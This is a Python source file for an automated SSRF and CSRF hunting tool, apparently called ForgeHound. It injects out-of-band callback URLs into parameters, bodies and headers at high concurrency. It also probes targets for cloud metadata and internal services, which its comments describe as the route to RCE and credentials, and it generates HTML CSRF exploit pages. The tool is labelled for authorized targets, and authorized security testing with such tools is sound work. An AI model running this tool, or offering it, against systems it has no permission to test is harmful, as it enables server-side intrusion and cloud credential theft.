#!/usr/bin/env python3
"""ssrf-csrf-hunter — automated SSRF + CSRF hunting with OOB confirmation.

Flow:
  1. take target (URL, or a file of URLs / a raw request)
  2. ask for a Collaborator link (Burp) — or auto-start interactsh if blank
  3. SSRF: inject OOB payloads into URL params + headers, correlate callbacks;
     response-based cloud-metadata + internal-port probing (the chain to RCE/creds)
  4. CSRF: form/token/SameSite analysis + active token-validation check + PoC gen
  5. report (console + findings.json + PoCs)

Authorized targets only.
"""
from __future__ import annotations

import argparse
import json
import os
import sys
import time
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import httpx

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from oob import make_oob                                   # noqa: E402
from payloads import (SSRF_PARAMS, SSRF_HEADERS, oob_payloads, CLOUD_METADATA,  # noqa: E402
                      METADATA_SIGNATURES, INTERNAL_PROBES, IMDS_BYPASS_HOSTS)
import csrf as csrfmod                                     # noqa: E402
import recon as reconmod                                   # noqa: E402
import re                                                  # noqa: E402

C = {"r": "\033[0;31m", "g": "\033[0;32m", "y": "\033[1;33m", "m": "\033[0;35m",
     "c": "\033[0;36m", "w": "\033[1;37m", "gr": "\033[0;90m", "b": "\033[1m", "n": "\033[0m"}
def log(m): print(m, flush=True)
def hit(m): print(f"  {C['r']}{C['b']}💥 VULN {C['n']}{C['r']}{m}{C['n']}", flush=True)
def info(m): print(f"  {C['g']}▸{C['n']} {m}", flush=True)
def warn(m): print(f"  {C['y']}!{C['n']} {C['gr']}{m}{C['n']}", flush=True)
def sec(m): print(f"\n{C['c']}{C['b']}┌─[ {m} ]{'─' * max(2, 58 - len(m))}{C['n']}", flush=True)

BANNER = f"""{C['m']}{C['b']}
  ▄████  ▒█████   ██▀███   ▄████ ▓█████  ██░ ██  ▒█████   █    ██  ███▄    █ ▓█████▄
 ██▒ ▀█▒▒██▒  ██▒▓██ ▒ ██▒██▒ ▀█▒▓█   ▀ ▓██░ ██▒▒██▒  ██▒ ██  ▓██▒ ██ ▀█   █ ▒██▀ ██▌
▒██░▄▄▄░▒██░  ██▒▓██ ░▄█ ▒██░▄▄▄░▒███   ▒██▀▀██░▒██░  ██▒▓██  ▒██░▓██  ▀█ ██▒░██   █▌
░▓█  ██▓▒██   ██░▒██▀▀█▄ ░▓█  ██▓▒▓█  ▄ ░▓█ ░██ ▒██   ██░▓▓█  ░██░▓██▒  ▐▌██▒░▓█▄   ▌
░▒▓███▀▒░ ████▓▒░░██▓ ▒██░▒▓███▀▒░▒████▒░▓█▒░██▓░ ████▓▒░▒▒█████▓ ▒██░   ▓██░░▒████▓
{C['n']}{C['gr']}  ─────────────────────────────────────────────────────────────────────{C['n']}
  {C['w']}{C['b']}ForgeHound{C['n']} {C['gr']}·{C['n']} {C['c']}SSRF + CSRF Request-Forgery Hunter{C['n']} {C['gr']}·{C['n']} {C['m']}@VangduSec{C['n']}
  {C['gr']}─────────────────────────────────────────────────────────────────────{C['n']}"""

META_RE = re.compile("|".join(METADATA_SIGNATURES), re.I)


# ── target loading ───────────────────────────────────────────────────────────
def load_targets(args) -> list[str]:
    urls = []
    if args.url:
        urls.append(args.url)
    if args.list and os.path.exists(args.list):
        urls += [l.strip() for l in open(args.list) if l.strip()]
    return list(dict.fromkeys(urls))


def with_param(url: str, param: str, value: str) -> str:
    p = urlparse(url)
    q = parse_qs(p.query, keep_blank_values=True)
    q[param] = [value]
    return urlunparse(p._replace(query=urlencode(q, doseq=True)))


def params_of(url: str) -> list[str]:
    return list(parse_qs(urlparse(url).query).keys())


# ── SSRF: OOB injection into params + headers (CONCURRENT) ───────────────────
def ssrf_oob(targets, oob, client, findings, workers=20, timeout=5):
    sec("SSRF — OOB injection (params + headers)")
    if not oob:
        warn("no OOB channel — skipping blind SSRF (response-based checks still run)")
        return
    # build the full task list up-front, then fire concurrently
    tasks = []   # each: callable doing one request
    for url in targets:
        host = urlparse(url).netloc
        candidates = list(dict.fromkeys(params_of(url) + SSRF_PARAMS))
        for pn in candidates:
            _, oobhost = oob.new_marker({"where": f"param:{pn}", "url": url})
            for _label, payload in oob_payloads(oobhost, host):
                u = with_param(url, pn, payload)
                tasks.append(lambda u=u: client.get(u, timeout=timeout))
            _, poobhost = oob.new_marker({"where": f"post-body:{pn}", "url": url})
            pv = f"http://{poobhost}/"
            tasks.append(lambda u=url, pn=pn, pv=pv: client.post(u, data={pn: pv}, timeout=timeout))
            tasks.append(lambda u=url, pn=pn, pv=pv: client.post(u, json={pn: pv}, timeout=timeout))
        for hn in SSRF_HEADERS:
            _, oobhost = oob.new_marker({"where": f"header:{hn}", "url": url})
            hv = f"http://{oobhost}/"
            tasks.append(lambda u=url, hn=hn, hv=hv: client.get(u, headers={hn: hv}, timeout=timeout))

    total = len(tasks)
    info(f"firing {total} OOB probes across {len(targets)} URL(s) — {workers} parallel ...")

    def _safe(t):
        try:
            t()
        except Exception:
            pass

    done = 0
    from concurrent.futures import ThreadPoolExecutor
    with ThreadPoolExecutor(max_workers=workers) as ex:
        for _ in ex.map(_safe, tasks):
            done += 1
            if done % 200 == 0 or done == total:
                pct = int(done * 100 / total) if total else 100
                print(f"\r  {C['gr']}  probes sent: {done}/{total} ({pct}%){C['n']}", end="", flush=True)
    print()
    info("all probes sent; waiting for callbacks ...")
    # poll for callbacks
    deadline = time.time() + (25 if oob.backend == "interactsh" else 3)
    seen: set[str] = set()
    while time.time() < deadline:
        new = oob.poll_hits() - seen
        for m in new:
            meta = oob.markers.get(m, {})
            hit(f"SSRF CONFIRMED (OOB callback) @ {meta.get('where')} on {meta.get('url')}")
            findings.append({"type": "ssrf-oob", "severity": "high", "confidence": "confirmed",
                             "where": meta.get("where"), "url": meta.get("url"), "marker": m})
        seen |= new
        time.sleep(2)
    if oob.backend == "burp" and not seen:
        warn(f"check your Burp Collaborator ({oob.domain}) for callbacks with these markers:")
        for m, meta in list(oob.markers.items())[:40]:
            print(f"    {m}.{oob.domain}  <-  {meta['where']} on {meta['url']}")


# ── SSRF: response-based cloud metadata + internal probing (the chain) ───────
def ssrf_response_based(targets, client, findings, workers=15, timeout=6):
    sec("SSRF — response-based (cloud metadata + internal ports)")
    from concurrent.futures import ThreadPoolExecutor

    def probe_meta(url, pn, label, murl, hdrs):
        try:
            r = client.get(with_param(url, pn, murl), headers=hdrs, timeout=timeout)
        except Exception:
            return
        if META_RE.search(r.text[:4000]):
            hit(f"SSRF → {label} reachable via param '{pn}' on {url}")
            findings.append({"type": "ssrf-metadata", "severity": "critical", "confidence": "firm",
                             "target": label, "param": pn, "url": url,
                             "evidence": r.text[:200].replace("\n", " ")})

    def probe_internal(url, pn, probe):
        try:
            r = client.get(with_param(url, pn, probe), timeout=timeout)
        except Exception:
            return
        if re.search(r"(?i)(redis|SSH-|connection refused|internal server|it works)", r.text[:1500]):
            findings.append({"type": "ssrf-internal", "severity": "high", "confidence": "tentative",
                             "param": pn, "url": url, "probe": probe})
            info(f"internal reachable? param '{pn}' → {probe} on {url} (verify)")

    jobs = []
    for url in targets:
        pnames = params_of(url) or ["url", "uri", "next", "dest", "image", "file"]
        for pn in pnames:
            for label, murl, hdrs in CLOUD_METADATA:
                jobs.append(lambda u=url, p=pn, l=label, m=murl, h=hdrs: probe_meta(u, p, l, m, h))
            for probe in INTERNAL_PROBES:
                jobs.append(lambda u=url, p=pn, pr=probe: probe_internal(u, p, pr))
    info(f"firing {len(jobs)} response-based probes — {workers} parallel ...")
    with ThreadPoolExecutor(max_workers=workers) as ex:
        list(ex.map(lambda j: j(), jobs))


# ── CSRF ─────────────────────────────────────────────────────────────────────
def csrf_scan(targets, client, outdir, findings):
    sec("CSRF — form / token / SameSite analysis")
    idx = 0
    for url in targets:
        for f in csrfmod.analyse_page(url, client, log=warn):
            tag = {"high": hit, "medium": info, "low": warn, "info": warn}.get(f.severity, info)
            tag(f"CSRF [{f.severity}] {f.reason} @ {f.action}")
            rec = {"type": "csrf", "severity": f.severity, "confidence": f.confidence,
                   "url": f.url, "action": f.action, "reason": f.reason}
            # generate a PoC for token-less state-changing forms
            if f.severity in ("medium", "high") and f.method == "POST":
                idx += 1
                poc = csrfmod.gen_poc(f, {"example_field": "1"}, outdir, idx)
                rec["poc"] = poc
                info(f"  PoC written: {poc}")
            findings.append(rec)


# ── main ─────────────────────────────────────────────────────────────────────
def main() -> int:
    ap = argparse.ArgumentParser(description="SSRF + CSRF hunter with OOB confirmation")
    ap.add_argument("-u", "--url", help="single target URL")
    ap.add_argument("-l", "--list", help="file of target URLs")
    ap.add_argument("-d", "--domain", help="bare domain — auto-crawl for param URLs")
    ap.add_argument("--crawl", action="store_true", help="also crawl the given -u/-l host")
    ap.add_argument("--collab", help="Burp Collaborator domain (blank => auto interactsh)")
    ap.add_argument("--cookie", help="Cookie header for authenticated testing")
    ap.add_argument("--header", action="append", default=[], help="extra header k:v (repeatable)")
    ap.add_argument("--proxy", help="e.g. http://127.0.0.1:8080")
    ap.add_argument("--insecure", action="store_true")
    ap.add_argument("--outdir", default="ssrf_csrf_out")
    ap.add_argument("--only", choices=["ssrf", "csrf"], help="run only one module")
    ap.add_argument("--no-oob", action="store_true", help="skip OOB (interactsh) startup")
    args = ap.parse_args()

    targets = load_targets(args)
    if not targets and not args.domain:
        ap.error("provide -u URL, -l FILE, or -d DOMAIN (with --crawl)")
    os.makedirs(args.outdir, exist_ok=True)

    print(BANNER)
    tgt_lbl = args.domain or args.url or args.list or "?"
    print(f"  {C['gr']}target{C['n']} {C['w']}{tgt_lbl}{C['n']}   {C['gr']}output{C['n']} {C['w']}{args.outdir}/{C['n']}\n")

    # auto-crawl: turn a bare domain into parameterised URLs (injection points)
    if args.domain or args.crawl:
        dom = args.domain or (targets[0] if targets else "")
        sec("URL HARVEST (crawl for injection points)")
        crawled = reconmod.harvest(dom, log=info)
        targets = list(dict.fromkeys(targets + crawled))
        if not targets:
            warn("no parameterised URLs found by crawl — provide -u/-l explicitly")
    info(f"targets: {len(targets)} | out: {args.outdir}")

    # ---- collaborator prompt (the requested UX) ----
    collab = args.collab
    if not collab and not args.no_oob and (args.only != "csrf"):
        try:
            collab = input(f"{C['y']}[?]{C['n']} Paste Collaborator/interactsh domain "
                           f"(ENTER = auto-start interactsh): ").strip()
        except EOFError:
            collab = ""

    headers = {}
    for h in args.header:
        if ":" in h:
            k, _, v = h.partition(":"); headers[k.strip()] = v.strip()
    if args.cookie:
        headers["Cookie"] = args.cookie
    ckw = {"timeout": 12, "verify": not args.insecure, "headers": headers,
           "follow_redirects": False}
    if args.proxy:
        ckw["proxy"] = args.proxy
    client = httpx.Client(**ckw)

    oob = None
    if args.only != "csrf" and not args.no_oob:
        oob = make_oob(collab or None, args.outdir, log=info)

    findings: list[dict] = []
    try:
        if args.only != "csrf":
            ssrf_oob(targets, oob, client, findings)
            ssrf_response_based(targets, client, findings)
        if args.only != "ssrf":
            csrf_scan(targets, client, args.outdir, findings)
    finally:
        if oob:
            oob.stop()
        client.close()

    # ---- report ----
    sec("REPORT")
    order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4, "tentative": 5}
    sevcol = {"critical": C["r"], "high": C["r"], "medium": C["y"], "low": C["c"],
              "info": C["gr"], "tentative": C["gr"]}
    findings.sort(key=lambda f: order.get(f["severity"], 9))
    if not findings:
        print(f"  {C['g']}✓ no SSRF/CSRF confirmed{C['n']}")
        print(f"  {C['gr']}  · no OOB callback = the injected params/headers are NOT server-fetched (not SSRF){C['n']}")
        print(f"  {C['gr']}  · keep polling your Collaborator — async/queued SSRF can call back late{C['n']}")
        print(f"  {C['gr']}  · thin results? the real surface is often behind auth — pass --cookie and target{C['n']}")
        print(f"  {C['gr']}    URL-fetching endpoints directly (-u .../api/custom-cdn?url=..., webhooks, import){C['n']}")
    for f in findings:
        col = sevcol.get(f["severity"], C["w"])
        what = f.get("where") or f.get("param") or f.get("target") or f.get("reason", "")
        where = f.get("url") or f.get("action", "")
        print(f"  {col}{C['b']}{f['severity'].upper():>8}{C['n']} {C['w']}{f['type']:<15}{C['n']} "
              f"{col}{what}{C['n']} {C['gr']}→ {where}{C['n']}")
    json.dump(findings, open(os.path.join(args.outdir, "findings.json"), "w"), indent=2)
    counts = {}
    for f in findings:
        counts[f["severity"]] = counts.get(f["severity"], 0) + 1
    chips = "  ".join(f"{sevcol.get(s, C['w'])}{C['b']}{counts.get(s,0)} {s.upper()}{C['n']}"
                      for s in ("critical", "high", "medium", "low") if counts.get(s))
    print(f"\n  {C['gr']}└{'─'*60}{C['n']}")
    print(f"   {chips or C['gr']+'0 findings'+C['n']}")
    print(f"   {C['gr']}report:{C['n']} {C['w']}{os.path.abspath(args.outdir)}/findings.json{C['n']}")
    pocs = [f for f in findings if f.get("poc")]
    if pocs:
        print(f"   {C['gr']}CSRF PoCs:{C['n']} {C['w']}{len(pocs)} HTML file(s) in {args.outdir}/{C['n']}")
    print(f"\n  {C['m']}{C['b']}ForgeHound{C['n']} {C['gr']}· hunt responsibly · @VangduSec{C['n']}\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
